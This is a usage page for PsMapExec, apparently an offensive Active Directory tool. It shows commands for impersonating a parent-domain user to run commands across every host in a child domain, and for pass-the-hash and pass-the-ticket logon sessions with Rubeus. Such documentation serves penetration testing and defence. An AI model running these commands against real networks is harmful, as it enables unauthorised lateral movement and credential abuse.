# Cross Domain Usage

PsMapExec has the ability to impersonate users on one domain to access resources on a different domain.

When accessing resources across domain and impersonating a user we need two parameters:


* Domain  : The target domain where we intended to access resources
* Username: This must be specified in UPN (User Principal Name) format — e.g., user@parent.local

```powershell
PsMapExec [Method] -Targets All -Domain child.security.local -username "Moe@Security.local" -Password "Password123" -Command "whoami"
```

In the command example shown above we are getting all computers in the domain child.security.local and impersonating the user Moe whose account resides in the security.local domain.

As security.local is a parent to the child domain child.security.local there is a trust between them and the user moe can access resources in the child domain.

### Current User Context

Alternatively Rubeus or Runas.exe can be used to create a new logon session for a user in an alternative domain. Simply create a new logon session and run PsMapExec within the new session and omit using any credential material.

Runas.exe is the most straightforward way of achieving this if you have a password for the user you wish to impersonate. Otherwise, Rubeus will need to be used if you need to use a Hash or a Kerberos ticket.

#### Create Logon session

```powershell
# Runas.exe
Runas.exe /user:[Domain]\[User] Powershell.exe
​
# Rubeus
Rubeus.exe createnetonly /program:c:\windows\system32\cmd.exe /show
​
# AskTGT and inject in new session
Rubeus.exe asktgt /user:[User] /domain:[Domain] /hash:[Hash] /ptt
```

Then load PsMapExec into the new logon session and run with without specifying any user credentials.

```powershell
PsMapExec [Method] -Targets All -Domain [Domain] -Command "whoami" 
```
